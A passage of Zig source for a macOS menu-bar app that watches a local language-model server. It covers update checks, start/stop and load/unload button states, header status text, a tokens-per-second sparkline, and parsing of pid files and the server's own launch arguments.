    sibling_brew: bool = false,
};

/// A running server updates itself (the page's `POST /v1/update`); with none, `sushi update` does; brew's is left to brew.
pub fn updatePath(a: UpdateAsk) UpdatePath {
    if (!a.available) return .none;
    if (a.server_command or a.sibling_brew) return .brew;
    return if (a.link == .offline) .cli else .server;
}

const day_ms: i64 = 24 * 3600 * 1000;
const retry_ms: i64 = 3600 * 1000;

/// Once a day, an hour after a failed check; `last_ms` 0 means never checked.
pub fn checkDue(last_ms: i64, now_ms: i64, last_ok: bool) bool {
    if (last_ms == 0) return true;
    return now_ms - last_ms >= (if (last_ok) day_ms else retry_ms);
}

/// Whether `model-settings.json` leaves the automatic sushi check on: only `server.update_check: false` turns it off,
/// and a file that is missing or not JSON leaves it on.
pub fn autoCheckOn(arena: std.mem.Allocator, settings_json: []const u8) bool {
    const Doc = struct { server: ?struct { update_check: ?bool = null } = null };
    const doc = std.json.parseFromSliceLeaky(Doc, arena, settings_json, .{ .ignore_unknown_fields = true }) catch return true;
    return (doc.server orelse return true).update_check orelse true;
}

/// The answer sushi's own cache (`update-check.json`) already holds, while it is under a day old; null when a
/// fresh look is due. Reading it is what keeps a bar launch from asking GitHub again.
pub fn cachedCheck(arena: std.mem.Allocator, cache_json: []const u8, now_s: i64, bar_version: []const u8) ?Check {
    const Doc = struct { checked_at: i64 = 0, latest: []const u8 = "" };
    const doc = std.json.parseFromSliceLeaky(Doc, arena, cache_json, .{ .ignore_unknown_fields = true }) catch return null;
    if (doc.checked_at <= 0 or now_s < doc.checked_at or now_s - doc.checked_at >= day_ms / 1000) return null;
    const latest = std.SemanticVersion.parse(doc.latest) catch return .up_to_date;
    const current = std.SemanticVersion.parse(bar_version) catch return .up_to_date;
    return if (latest.order(current) == .gt) .{ .available = doc.latest } else .up_to_date;
}

pub fn relaunchNeeded(launched: []const u8, installed: []const u8) bool {
    return launched.len > 0 and installed.len > 0 and !std.mem.eql(u8, launched, installed);
}

pub const Busy = enum { none, checking, updating };

pub const UpdateView = struct {
    bar_version: []const u8 = "",
    server_version: []const u8 = "",
    latest: []const u8 = "",
    available: bool = false,
    command: []const u8 = "",
    note: []const u8 = "",
    busy: Busy = .none,
    path: UpdatePath = .none,
    checked: CheckResult = .none,
    /// The model the watched server has loaded: an update through the server unloads it.
    model: []const u8 = "",
    /// The Homebrew command was copied a moment ago.
    copied: bool = false,
};

/// The update item's label, or null while there is nothing newer.
pub fn updateLabel(buf: []u8, v: UpdateView) ?[]const u8 {
    if (!v.available) return null;
    return std.fmt.bufPrint(buf, "Update to sushi {s}", .{v.latest}) catch "Update";
}

pub fn copyLabel(buf: []u8, command: []const u8) []const u8 {
    return std.fmt.bufPrint(buf, "Copy “{s}”", .{command}) catch "Copy command";
}

/// How long "Copied" stays on the button and the menu item.
pub const copied_ms: i64 = 10_000;

pub fn copiedNow(at_ms: i64, now_ms: i64) bool {
    return at_ms > 0 and now_ms - at_ms < copied_ms;
}

pub fn updateEnabled(v: UpdateView) bool {
    return v.available and v.busy == .none and (v.path == .server or v.path == .cli);
}

/// An update through a server that has a model loaded restarts it mid-request: the user is asked first.
pub fn updateNeedsConfirm(v: UpdateView) bool {
    return v.available and v.path == .server and v.model.len > 0;
}

pub fn updateConfirmInfo(buf: []u8, port: u16, model: []const u8) []const u8 {
    return std.fmt.bufPrint(buf, "The server on port {d} restarts and unloads {s}; a request in progress is lost.", .{ port, model }) catch "The server restarts and unloads its model.";
}

pub const ButtonAction = enum { none, check, update, copy_command };

/// How the last check the user asked for ended; the quiet daily checks do not set it.
pub const CheckResult = enum { none, up_to_date, failed };

/// How long an answer stays on the button once the menu is closed and opened again.
pub const result_shown_ms: i64 = 60_000;

/// `last`, unless the menu was opened `result_shown_ms` or more after it was given.
pub fn shownResult(last: CheckResult, at_ms: i64, open_ms: i64) CheckResult {
    return if (open_ms - at_ms >= result_shown_ms) .none else last;
}

pub const UpdateState = enum { idle, checking, up_to_date, available, failed, updating, brew_copy, copied };

pub fn updateState(v: UpdateView) UpdateState {
    switch (v.busy) {
        .checking => return .checking,
        .updating => return .updating,
        .none => {},
    }
    if (v.available and v.path == .brew) {
        if (safeUpgradeCommand(v.command) == .none) return .idle;
        return if (v.copied) .copied else .brew_copy;
    }
    if (v.available and updateEnabled(v)) return .available;
    return switch (v.checked) {
        .up_to_date => .up_to_date,
        .failed => .failed,
        .none => .idle,
    };
}

/// The menu's one update button. `accent` is the brand orange. The menu stays open for the answer of a check, the
/// progress of an update and the "Copied" of a Homebrew command; it closes before an update that asks first.
pub const UpdateButton = struct { state: UpdateState, label: []const u8, symbol: []const u8, tip: []const u8, accent: bool, enabled: bool, action: ButtonAction, closes_menu: bool = false, spinner: bool = false };

pub fn updateButton(buf: []u8, v: UpdateView) UpdateButton {
    const check_symbol = "arrow.triangle.2.circlepath";
    const st = updateState(v);
    return switch (st) {
        .checking => .{ .state = st, .label = "Checking…", .symbol = check_symbol, .tip = "Checking for updates", .accent = false, .enabled = false, .action = .none, .spinner = true },
        .updating => .{ .state = st, .label = "Updating…", .symbol = "arrow.down.circle", .tip = "Updating sushi", .accent = false, .enabled = false, .action = .none, .spinner = true },
        .up_to_date => .{ .state = st, .label = "Up to date", .symbol = "checkmark", .tip = "sushi is up to date", .accent = false, .enabled = false, .action = .none },
        .failed => .{ .state = st, .label = "Retry", .symbol = check_symbol, .tip = "The check failed: click to try again", .accent = false, .enabled = true, .action = .check },
        .brew_copy => .{ .state = st, .label = "Upgrade", .symbol = "doc.on.doc", .tip = copyLabel(buf, safeUpgradeCommand(v.command).text().?), .accent = true, .enabled = true, .action = .copy_command },
        .copied => .{ .state = st, .label = "Copied", .symbol = "checkmark", .tip = "Paste it in a terminal to upgrade", .accent = false, .enabled = true, .action = .copy_command },
        .available => .{ .state = st, .label = "Update", .symbol = "arrow.down.circle", .tip = updateLabel(buf, v) orelse "Update", .accent = true, .enabled = true, .action = .update, .closes_menu = updateNeedsConfirm(v) },
        .idle => .{ .state = st, .label = "Check", .symbol = check_symbol, .tip = "Check for Updates", .accent = false, .enabled = true, .action = .check },
    };
}

// ── Menu ─────────────────────────────────────────────────────────────────

pub const Page = enum {
    dashboard,
    chat,
    models,
    settings,

    fn path(p: Page) []const u8 {
        return switch (p) {
            .dashboard => "/",
            .chat => "/chat",
            .models => "/models",
            .settings => "/settings",
        };
    }
};

pub fn pageUrl(buf: []u8, origin: []const u8, page: Page) []const u8 {
    return std.fmt.bufPrint(buf, "{s}{s}", .{ origin, page.path() }) catch "";
}

pub const Server = struct {
    link: Link,
    model: ?[]const u8 = null,
    /// A server sushibar started is alive, verified by its pid file.
    ours_alive: bool = false,
    sushi_found: bool = true,
    port: u16 = default_port,
    /// A sushi that sushibar did not necessarily start listens on the watched port.
    sushi_listening: bool = false,
    /// Something that is not a sushi answers connections on the watched port.
    port_taken: bool = false,
    /// The watched port was just chosen and the first poll has not come back.
    connecting: bool = false,
    /// A Stop sent a while ago has not taken: the same pid still listens (`stopStuck`).
    stop_stuck: bool = false,
    /// A Stop was sent and the sushi it signalled has not exited yet (`stillStopping`).
    stopping: bool = false,
};

pub fn statusLine(buf: []u8, s: Server) []const u8 {
    if (s.connecting) return std.fmt.bufPrint(buf, "Port {d}: connecting…", .{s.port}) catch "Connecting…";
    const text = switch (s.link) {
        .offline => if (s.stopping)
            std.fmt.bufPrint(buf, "Port {d}: stopping", .{s.port})
        else if (s.ours_alive)
            std.fmt.bufPrint(buf, "Port {d}: starting", .{s.port})
        else if (s.port_taken)
            std.fmt.bufPrint(buf, "Port {d}: in use by another program", .{s.port})
        else if (!s.sushi_found)
            std.fmt.bufPrint(buf, "Port {d}: not running (sushi not found beside sushibar)", .{s.port})
        else
            std.fmt.bufPrint(buf, "Port {d}: not running", .{s.port}),
        .unauthorized => std.fmt.bufPrint(buf, "Port {d}: running (API key required)", .{s.port}),
        .metrics_off => std.fmt.bufPrint(buf, "Port {d}: running, metrics off", .{s.port}),
        .silent => std.fmt.bufPrint(buf, "Port {d}: not answering", .{s.port}),
        .up => if (s.model) |m|
            std.fmt.bufPrint(buf, "Port {d}: {s}", .{ s.port, m })
        else
            std.fmt.bufPrint(buf, "Port {d}: running, no model loaded", .{s.port}),
    };
    return text catch "Server";
}

pub const Enabled = struct { start: bool, stop: bool };

pub fn enabled(s: Server) Enabled {
    return .{
        .start = s.sushi_found and s.link == .offline and !s.ours_alive and !s.port_taken and !s.connecting and !s.stopping,
        .stop = s.ours_alive or s.sushi_listening,
    };
}

pub const ToggleAction = enum { none, start, stop, force_stop };
pub const Toggle = struct { label: []const u8, enabled: bool, action: ToggleAction, symbol: []const u8, tip: []const u8 = "" };

/// The one Start/Stop item: Stop (with an ellipsis when it asks first) wherever a sushi listens on the port.
pub fn toggle(s: Server, stopping: bool) Toggle {
    if (stopping) return .{ .label = "Stopping…", .enabled = false, .action = .none, .symbol = "hourglass" };
    if (s.stop_stuck and (s.ours_alive or s.sushi_listening)) return .{ .label = "Force Stop", .enabled = true, .action = .force_stop, .symbol = "xmark.octagon", .tip = "Kill the server that did not stop" };
    if (s.ours_alive and s.link == .offline) return .{ .label = "Starting…", .enabled = false, .action = .none, .symbol = "hourglass" };
    if (s.ours_alive or s.sushi_listening)
        return .{ .label = if (s.ours_alive) "Stop Server" else "Stop Server…", .enabled = true, .action = .stop, .symbol = "stop.fill", .tip = "Stop the server" };
    const can = enabled(s).start;
    return .{ .label = "Start Server", .enabled = can, .action = if (can) .start else .none, .symbol = "play.fill", .tip = if (can) "Start the server with no model" else "" };
}

pub const ModelIn = struct {
    link: Link,
    connecting: bool = false,
    /// A server sushibar started is alive and has not answered yet.
    starting: bool = false,
    /// The model the watched server has loaded.
    model: ?[]const u8 = null,
    /// The model the server last had loaded, the only one Load brings back.
    last_model: []const u8 = "",
    /// A load, from here or the web page, is running.
    loading: bool = false,
    unloading: bool = false,
    /// A load or unload that runs on another port: one model operation runs at a time.
    other: ModelOp = .{},
};

/// A load or unload in flight; `port` 0 is none.
pub const ModelOp = struct { port: u16 = 0, unload: bool = false, model: []const u8 = "" };

pub const ModelAction = enum { none, load, unload };

/// `why` is the line the menu shows under the buttons while the button is off and nothing is running.
pub const ModelButton = struct { label: []const u8, symbol: []const u8, tip: []const u8, enabled: bool, spinner: bool, action: ModelAction, why: []const u8 };

/// The one Load/Unload button. Load asks a server that already answers for the last model; it is never offered
/// before that, so a Start can never load.
pub fn modelButton(buf: []u8, in: ModelIn) ModelButton {
    if (in.unloading) return .{ .label = "Unloading…", .symbol = "", .tip = "Unloading the model", .enabled = false, .spinner = true, .action = .none, .why = "" };
    if (in.loading) return .{ .label = "Loading…", .symbol = "", .tip = "Loading the model", .enabled = false, .spinner = true, .action = .none, .why = "" };
    const why: []const u8 = if (in.connecting)
        "Looking for a server"
    else switch (in.link) {
        .offline => if (in.starting) "Waiting for the server to answer" else "Start the server to load a model",
        .silent => "The server does not answer",
        .unauthorized => "The server requires an API key",
        .up, .metrics_off => "",
    };
    if (why.len == 0 and in.other.port != 0) {
        var name: [48]u8 = undefined;
        const line = std.fmt.bufPrint(buf, "{s} {s} on port {d}…", .{ if (in.other.unload) "Unloading" else "Loading", fitNote(&name, in.other.model, name.len), in.other.port }) catch "Another model operation is running";
        return .{ .label = if (in.model != null) "Unload" else "Load", .symbol = if (in.model != null) "eject.fill" else "arrow.down.circle", .tip = "", .enabled = false, .spinner = false, .action = .none, .why = line };
    }
    if (why.len == 0 and in.model != null) {
        const tip = std.fmt.bufPrint(buf, "Unload {s}; the server keeps running", .{in.model.?}) catch "Unload the model";
        return .{ .label = "Unload", .symbol = "eject.fill", .tip = tip, .enabled = true, .spinner = false, .action = .unload, .why = "" };
    }
    if (why.len == 0 and in.last_model.len > 0) {
        const tip = std.fmt.bufPrint(buf, "Load {s}", .{in.last_model}) catch "Load the last model";
        return .{ .label = "Load", .symbol = "arrow.down.circle", .tip = tip, .enabled = true, .spinner = false, .action = .load, .why = "" };
    }
    return .{ .label = "Load", .symbol = "arrow.down.circle", .tip = "", .enabled = false, .spinner = false, .action = .none, .why = if (why.len > 0) why else "No model to load yet: pick one in Models" };
}

/// The Stop last sent: the pid signalled, its port, and when the menu stops saying Stopping….
pub const StopSent = struct { pid: i32 = 0, port: u16 = 0, deadline_ms: i64 = 0 };

/// The Stop has not taken: past its deadline the pid it signalled still serves the watched port (`serving_pid`: the
/// started server's verified pid, else the sushi listening there).
pub fn stopStuck(sent: StopSent, watched: u16, now_ms: i64, serving_pid: i32) bool {
    return sent.pid > 0 and sent.port == watched and now_ms >= sent.deadline_ms and serving_pid == sent.pid;
}

/// Stopping… lasts from a Stop until the sushi it signalled has exited, at most until `deadline_ms`: a sushi closes
/// its port before it has finished shutting down.
pub fn stillStopping(deadline_ms: i64, now_ms: i64, link: Link, signalled_alive: bool) bool {
    return now_ms < deadline_ms and (link != .offline or signalled_alive);
}

pub fn stuckNote(buf: []u8, port: u16) []const u8 {
    return std.fmt.bufPrint(buf, "Port {d}: the server did not stop", .{port}) catch "The server did not stop";
}

pub const QuitButton = struct { label: []const u8, tip: []const u8, stops: bool };

/// Quit leaves the servers sushibar started running; with Option held while there are any, it stops them too.
pub fn quitButton(buf: []u8, option: bool, started: usize) QuitButton {
    if (started == 0) return .{ .label = "Quit", .tip = "Quit sushibar (⌘Q)", .stops = false };
    if (!option) return .{ .label = "Quit", .tip = if (started == 1) "Quit sushibar (⌘Q); the server it started keeps running. Hold ⌥ to stop it too" else "Quit sushibar (⌘Q); the servers it started keep running. Hold ⌥ to stop them too", .stops = false };
    const tip = if (started == 1)
        "Quit sushibar and stop the server it started"
    else
        std.fmt.bufPrint(buf, "Quit sushibar and stop the {d} servers it started", .{started}) catch "Quit sushibar and stop the servers it started";
    return .{ .label = "Quit & Stop", .tip = tip, .stops = true };
}

/// The pages need a server that answers.
pub fn openEnabled(link: Link) bool {
    return link != .offline and link != .silent;
}

// ── The header card ──────────────────────────────────────────────────────

pub const Tone = enum { green, orange, grey };
pub const Pill = struct { label: []const u8, tone: Tone };

pub fn pillFor(in: HeaderIn) Pill {
    if (in.updating) return .{ .label = "Updating…", .tone = .orange };
    if (in.connecting) return .{ .label = "Connecting…", .tone = .grey };
    return switch (in.link) {
        .offline => if (in.starting)
            .{ .label = "Starting", .tone = .orange }
        else if (in.port_taken)
            .{ .label = "Port in use", .tone = .orange }
        else if (!in.sushi_found)
            .{ .label = "No sushi", .tone = .orange }
        else
            .{ .label = "Stopped", .tone = .grey },
        .unauthorized => .{ .label = "Key needed", .tone = .orange },
        .metrics_off => .{ .label = "Metrics off", .tone = .grey },
        .silent => .{ .label = "Not answering", .tone = .orange },
        .up => if (in.loading) .{ .label = "Loading", .tone = .orange } else if (in.model == null) .{ .label = "No model", .tone = .grey } else .{ .label = "Running", .tone = .green },
    };
}

pub fn thousands(buf: []u8, n: u64) []const u8 {
    var digits: [20]u8 = undefined;
    const d = std.fmt.bufPrint(&digits, "{d}", .{n}) catch return "?";
    var i: usize = 0;
    for (d, 0..) |c, k| {
        if (k > 0 and (d.len - k) % 3 == 0 and i < buf.len) {
            buf[i] = ',';
            i += 1;
        }
        if (i < buf.len) {
            buf[i] = c;
            i += 1;
        }
    }
    return buf[0..i];
}

pub const HeaderIn = struct {
    link: Link,
    port: u16,
    loading: bool = false,
    updating: bool = false,
    starting: bool = false,
    connecting: bool = false,
    /// Why Start is off while nothing answers.
    port_taken: bool = false,
    sushi_found: bool = true,
    /// The model Load brings back.
    last_model: []const u8 = "",
    model: ?[]const u8 = null,
    loop: ?LoopInfo = null,
    pack_update: ?PackUpdate = null,
    mem_mb: ?u64 = null,
    bar_version: []const u8 = "",
    /// The running server's version; shown only when it differs from `bar_version`.
    server_version: []const u8 = "",
    update_available: bool = false,
    latest: []const u8 = "",
    decoding: bool = false,
    live: ?f64 = null,
    last: ?f64 = null,
    last_prefill: ?f64 = null,
    gpu_mhz: ?u64 = null,
    gpu_pct: ?u64 = null,
    /// The watched server's listener is bound to a LAN address.
    lan: bool = false,
};

pub const Stat = struct { value: []const u8, label: []const u8 };

pub const Header = struct {
    color_icon: bool,
    version: []const u8,
    /// The end of `version` that the card draws in the accent colour.
    version_tail: []const u8,
    pill: Pill,
    line1: []const u8,
    /// Status line under the model: active looped-reasoning mode; empty when off.
    loop_line: []const u8,
    /// Accent line under the model: a newer pack revision is published; empty when not.
    pack_line: []const u8,
    line2: []const u8,
    /// `line1` is a link to the web Models page.
    line1_models: bool,
    show_stats: bool,
    stats: [3]Stat,
    a11y: []const u8,
};

const dash = "–";

fn fmt(a: std.mem.Allocator, comptime f: []const u8, args: anytype) []const u8 {
    return std.fmt.allocPrint(a, f, args) catch "";
}

/// The header's port line names a LAN bind beside the port.
fn lanTail(lan: bool) []const u8 {
    return if (lan) " · LAN" else "";
}

/// Formats an active looped-reasoning summary (e.g. `"3 Loops Reasoning, CD=0.3"` or `"2 Loops Reasoning"`).
pub fn formatLoopLine(a: std.mem.Allocator, lp: LoopInfo) []const u8 {
    if (!lp.active or lp.depth == 0) return "";
    const unit = if (lp.depth == 1) "Loop" else "Loops";
    if (std.math.isFinite(lp.cd_omega) and lp.cd_omega >= 0.0005 and lp.cd_omega <= 100.0) {
        var buf: [32]u8 = undefined;
        if (std.fmt.bufPrint(&buf, "{d:.3}", .{lp.cd_omega})) |raw| {
            const trimmed = std.mem.trimEnd(u8, std.mem.trimEnd(u8, raw, "0"), ".");
            return fmt(a, "{d} {s} Reasoning, CD={s}", .{ lp.depth, unit, trimmed });
        } else |_| {}
    }
    return fmt(a, "{d} {s} Reasoning", .{ lp.depth, unit });
}

/// Everything the menu's header card shows, as strings; the view only draws them.
pub fn buildHeader(a: std.mem.Allocator, in: HeaderIn) !Header {
    var h: Header = undefined;
    h.color_icon = answering(in.link) and !in.connecting;
    h.line1_models = false;
    h.pill = pillFor(in);
    h.version_tail = "";
    const base = if (in.server_version.len > 0 and in.bar_version.len > 0 and !std.mem.eql(u8, in.server_version, in.bar_version))
        fmt(a, "{s} · server {s}", .{ in.bar_version, in.server_version })
    else
        in.bar_version;
    h.version = if (in.update_available and in.latest.len > 0)
        fmt(a, "{s}{s}", .{ base, blk: {
            h.version_tail = fmt(a, " · {s} available", .{in.latest});
            break :blk h.version_tail;
        } })
    else
        base;
    if (in.connecting) {
        h.line1 = "Looking for a server";
        h.line2 = fmt(a, "Port {d}", .{in.port});
    } else if (in.link == .offline) {
        h.line2 = fmt(a, "Port {d}", .{in.port});
        if (in.starting) {
            h.line1 = "Waiting for the server to answer";
        } else if (in.port_taken) {
            h.line1 = "Another program holds this port";
            h.line2 = fmt(a, "Port {d} · pick another in the Port menu", .{in.port});
        } else if (!in.sushi_found) {
            h.line1 = "sushi is not beside sushibar";
            h.line2 = fmt(a, "Port {d} · reinstall sushi", .{in.port});
        } else {
            h.line1 = fmt(a, "Ready to start · port {d}", .{in.port});
            h.line2 = if (in.last_model.len > 0) in.last_model else "No model to load yet";
        }
    } else if (in.link == .silent) {
        h.line1 = "Holds the port, does not answer";
        h.line2 = fmt(a, "Port {d} · stop it from the menu", .{in.port});
    } else if (in.link == .unauthorized) {
        h.line1 = "The server requires an API key";
        h.line2 = fmt(a, "Port {d} · its stats are hidden", .{in.port});
    } else if (in.model) |m| {
        h.line1 = m;
        h.line2 = if (in.mem_mb) |mb|
            fmt(a, "Port {d}{s} · {d:.1} GB in use", .{ in.port, lanTail(in.lan), @as(f64, @floatFromInt(mb)) / 1024.0 })
        else
            fmt(a, "Port {d}{s}", .{ in.port, lanTail(in.lan) });
    } else if (in.last_model.len > 0) {
        h.line1 = fmt(a, "Ready to load · port {d}", .{in.port});
        h.line2 = in.last_model;
    } else {
        h.line1 = "Open Models to load one";
        h.line1_models = true;
        h.line2 = fmt(a, "Port {d}{s}", .{ in.port, lanTail(in.lan) });
    }
    h.show_stats = in.link == .up and in.model != null;
    h.loop_line = "";
    if ((in.link == .up or in.link == .metrics_off) and !in.loading and in.model != null) if (in.loop) |lp| {
        h.loop_line = formatLoopLine(a, lp);
    };
    h.pack_line = "";
    if (in.link == .up and !in.loading and in.model != null) if (in.pack_update) |u| {
        h.pack_line = fmt(a, "Pack {s} available (you have {s})", .{ u.latest, u.current });
    };

    var tmp: [32]u8 = undefined;
    const speed: ?f64 = if (in.decoding) in.live else in.last;
    h.stats[0] = .{
        .value = if (speed) |t| try a.dupe(u8, speedText(&tmp, t)) else dash,
        .label = if (!in.decoding and in.last != null) "LAST GEN TOK/S" else "GEN TOK/S",
    };
    h.stats[1] = .{
        .value = if (in.last_prefill) |t| blk: {
            const r = @round(t);
            break :blk if (r >= 0 and r < 0x1p64) try a.dupe(u8, thousands(&tmp, @intFromFloat(r))) else dash;
        } else dash,
        .label = "PROMPT TOK/S",
    };
    const mhz_ok = (in.gpu_mhz orelse 0) > 0;
    h.stats[2] = if (in.gpu_pct) |p| .{
        .value = fmt(a, "{d}%", .{p}),
        .label = if (mhz_ok) fmt(a, "GPU · {s} MHZ", .{thousands(&tmp, in.gpu_mhz.?)}) else "GPU",
    } else .{ .value = if (mhz_ok) try a.dupe(u8, thousands(&tmp, in.gpu_mhz.?)) else dash, .label = "GPU MHZ" };

    var state_word: [24]u8 = undefined;
    const word = std.ascii.lowerString(&state_word, if (in.link == .offline and !in.starting) "stopped" else h.pill.label);
    var out = fmt(a, "sushi {s} on port {d}", .{ word, in.port });
    if (in.link == .offline and !in.starting) out = fmt(a, "sushi stopped, port {d}", .{in.port});
    if (in.model) |m| out = fmt(a, "{s}, {s}", .{ out, m });
    if (h.loop_line.len > 0) out = fmt(a, "{s}, {s}", .{ out, h.loop_line });
    if (speed) |t| out = fmt(a, "{s}, {s}generation speed {d:.0} tokens per second", .{ out, if (in.decoding) "" else "last ", t });
    h.a11y = out;
    return h;
}

// ── The sparkline ────────────────────────────────────────────────────────

/// `x` is 0 (window start) to 1 (now), `v` the decode tok/s over the interval ending there; `gap` means no line
/// joins it to the point before (server down, a restart, the first point).
pub const SparkPoint = struct { x: f32, v: f32, gap: bool };

pub const PlotPoint = struct { x: f64, y: f64, gap: bool };

/// Sparkline points in view coordinates: the window spans `left` to `left + inner_w`, and the series' own peak (plus
/// a tenth of headroom) sits at `top`, zero at `bottom`.
pub fn plotSpark(out: []PlotPoint, pts: []const SparkPoint, left: f64, inner_w: f64, top: f64, bottom: f64) []PlotPoint {
    var peak: f64 = 1;
    for (pts) |p| peak = @max(peak, p.v);
    peak *= 1.1;
    const n = @min(out.len, pts.len);
    for (pts[0..n], 0..) |p, i| {
        const x01 = std.math.clamp(@as(f64, p.x), 0, 1);
        out[i] = .{ .x = left + x01 * inner_w, .y = bottom - std.math.clamp(p.v / peak, 0, 1) * (bottom - top), .gap = p.gap };
    }
    return out[0..n];
}

/// The scale the sparkline is drawn to: its peak and the span it covers.
pub fn sparkCaption(buf: []u8, pts: []const SparkPoint, window_ms: i64) []const u8 {
    if (pts.len < 2) return "";
    var peak: f32 = 0;
    for (pts) |p| peak = @max(peak, p.v);
    return std.fmt.bufPrint(buf, "peak {d:.0} tok/s · last {d} min", .{ peak, @divTrunc(window_ms, 60_000) }) catch "";
}

const spark_max_dt_ms: i64 = 5000;

pub fn sparkPoints(out: []SparkPoint, hist: []const Hist, now_ms: i64, window_ms: i64) []SparkPoint {
    if (window_ms <= 0) return out[0..0];
    var n: usize = 0;
    const start = now_ms -| window_ms;
    var prev_emitted = false;
    var i: usize = 1;
    while (i < hist.len and n < out.len) : (i += 1) {
        const a = hist[i - 1];
        const b = hist[i];
        if (b.t_ms < start) continue;
        const dt = b.t_ms -| a.t_ms;
        const x: f32 = @floatCast(@min(1.0, @as(f64, @floatFromInt(b.t_ms -| start)) / @as(f64, @floatFromInt(window_ms))));
        if (b.gen < a.gen or dt <= 0) {
            out[n] = .{ .x = x, .v = 0, .gap = true };
            prev_emitted = true;
            n += 1;
            continue;
        }
        const rate = @as(f64, @floatFromInt(b.gen - a.gen)) * 1000.0 / @as(f64, @floatFromInt(dt));
        out[n] = .{ .x = x, .v = @floatCast(rate), .gap = !prev_emitted or dt > spark_max_dt_ms };
        prev_emitted = true;
        n += 1;
    }
    return out[0..n];
}

// ── Pid files and processes ──────────────────────────────────────────────

pub const PidEntry = struct { pid: i32, port: u16 };

/// A pid file holds `<pid> <port>`.
pub fn parsePidFile(text: []const u8) ?PidEntry {
    var it = std.mem.tokenizeAny(u8, text, " \t\r\n");
    const pid = std.fmt.parseInt(i32, it.next() orelse return null, 10) catch return null;
    const port = std.fmt.parseInt(u16, it.next() orelse return null, 10) catch return null;
    if (pid <= 0 or it.next() != null) return null;
    return .{ .pid = pid, .port = port };
}

/// A server sushibar started: `answered` once it replied to a probe, which tells "did not start" from "exited".
pub const Started = struct { pid: i32 = 0, port: u16 = 0, answered: bool = false, stopping: bool = false };

pub fn markAnswered(table: []Started, port: u16) void {
    for (table) |*st| if (st.pid != 0 and st.port == port) {
        st.answered = true;
    };
}

/// The ports of started servers that have not answered yet, which the scan asks.
pub fn unansweredPorts(table: []const Started, out: []u16) []u16 {
    var n: usize = 0;
    for (table) |st| if (st.pid != 0 and !st.answered and n < out.len) {
        out[n] = st.port;
        n += 1;
    };
    return out[0..n];
}

/// The note for a started server that ended on its own.
pub fn startedExitNote(buf: []u8, st: Started, how: Exit) []const u8 {
    return if (st.answered) exitedNote(buf, st.port, how) else startFailedNote(buf, st.port, how);
}

/// `<prefix><port>.pid` records a server sushibar started on that port.
pub const server_pid_prefix = "sushibar-server-";

pub fn serverPidPort(name: []const u8) ?u16 {
    if (!std.mem.startsWith(u8, name, server_pid_prefix) or !std.mem.endsWith(u8, name, ".pid")) return null;
    return parsePort(name[server_pid_prefix.len .. name.len - ".pid".len]);
}

pub fn formatPidFile(buf: []u8, e: PidEntry) []const u8 {
    return std.fmt.bufPrint(buf, "{d} {d}\n", .{ e.pid, e.port }) catch "";
}

/// What the process table says about a pid. `exe` is null when the pid is gone.
pub const Probe = struct { exe: ?[]const u8, args: ?[]const u8 = null };

/// A pid file counts only while its pid is still the program that wrote it (pids are reused): `want_exe` names the
/// executable, and a server must still carry `--serve --port <entry.port>`.
pub fn pidAlive(e: PidEntry, probe: Probe, want_exe: []const u8, server: bool) bool {
    const exe = probe.exe orelse return false;
    if (!std.mem.eql(u8, std.fs.path.basename(exe), want_exe)) return false;
    return !server or argsServe(probe.args orelse return false, e.port);
}

/// The arguments of a KERN_PROCARGS2 buffer (argc, the executable path, NUL padding, then argc NUL-separated
/// strings): the environment that follows them is never yielded.
const ProcArgs = struct {
    it: std.mem.SplitIterator(u8, .scalar),
    left: usize,

    fn init(args: []const u8) ?ProcArgs {
        if (args.len < 4) return null;
        const argc: usize = @intCast(@max(0, std.mem.readInt(i32, args[0..4], builtin.cpu.arch.endian())));
        var it = std.mem.splitScalar(u8, args[4..], 0);
        _ = it.next();
        while (it.peek()) |s| : (_ = it.next()) if (s.len > 0) break;
        return .{ .it = it, .left = argc };
    }

    fn next(self: *ProcArgs) ?[]const u8 {
        if (self.left == 0) return null;
        self.left -= 1;
        return self.it.next();
    }

    /// `name`'s value in the environment that follows the arguments; call once `next` is done.
    fn env(self: *ProcArgs, name: []const u8) ?[]const u8 {
        while (self.it.next()) |e| {
            if (e.len > name.len and e[name.len] == '=' and std.mem.startsWith(u8, e, name)) return e[name.len + 1 ..];
        }
        return null;
    }
};

/// The key the server was started with: `--admin-key <key>` / `--admin-key-env <VAR>` (preferred, since an admin
/// key authorizes both admin and inference/metrics routes) or `--api-key <key>` / `--api-key-env <VAR>` read from
/// the server's own environment; within each pair the last flag wins, as the server reads them. Null with none or empty.
pub fn argsApiKey(args: []const u8) ?[]const u8 {
    var it = ProcArgs.init(args) orelse return null;
    var prev: []const u8 = "";
    var api_key: ?[]const u8 = null;
    var api_var: ?[]const u8 = null;
    var admin_key: ?[]const u8 = null;
    var admin_var: ?[]const u8 = null;
    while (it.next()) |a| {
        if (std.mem.eql(u8, prev, "--admin-key")) {
            admin_key = a;
            admin_var = null;
            prev = "";
        } else if (std.mem.eql(u8, prev, "--admin-key-env")) {
            admin_var = a;
            admin_key = null;
            prev = "";
        } else if (std.mem.eql(u8, prev, "--api-key")) {
            api_key = a;
            api_var = null;
            prev = "";
        } else if (std.mem.eql(u8, prev, "--api-key-env")) {
            api_var = a;
            api_key = null;
            prev = "";
        } else {
            prev = a;
        }
    }
    const env_start = it;
    if (admin_var) |n| {
        var env_it = env_start;
        admin_key = env_it.env(n);
    }
    if (admin_key) |k| if (k.len > 0) return k;
    if (api_var) |n| {
        var env_it = env_start;
        api_key = env_it.env(n);
    }
    const k = api_key orelse return null;
    return if (k.len > 0) k else null;
}

pub fn argsServe(args: []const u8, port: u16) bool {
    var it = ProcArgs.init(args) orelse return false;
    var want: [8]u8 = undefined;
    const port_text = std.fmt.bufPrint(&want, "{d}", .{port}) catch return false;
    var serving = false;
    var last_port: ?[]const u8 = null;
    var prev: []const u8 = "";
    while (it.next()) |a| {
        if (std.mem.eql(u8, prev, "--port")) {
            last_port = a;
            prev = "";
            continue;
        }
        if (std.mem.eql(u8, a, "--serve")) {
            serving = true;
        } else if (std.mem.startsWith(u8, a, "--port=")) {
            last_port = a["--port=".len..];
        }
        prev = a;
    }
    return serving and last_port != null and std.mem.eql(u8, last_port.?, port_text);
}

/// The value of `--log-file` in a process's arguments; the last one wins, as the server reads them.
pub fn argsLogFile(args: []const u8) ?[]const u8 {
    var it = ProcArgs.init(args) orelse return null;
    var prev: []const u8 = "";
    var out: ?[]const u8 = null;
    while (it.next()) |a| : (prev = a) if (std.mem.eql(u8, prev, "--log-file")) {
        out = a;
    };
    return out;
}

/// `name` in the directory of the running executable.
pub fn siblingPath(buf: []u8, exe_path: []const u8, name: []const u8) ?[]const u8 {
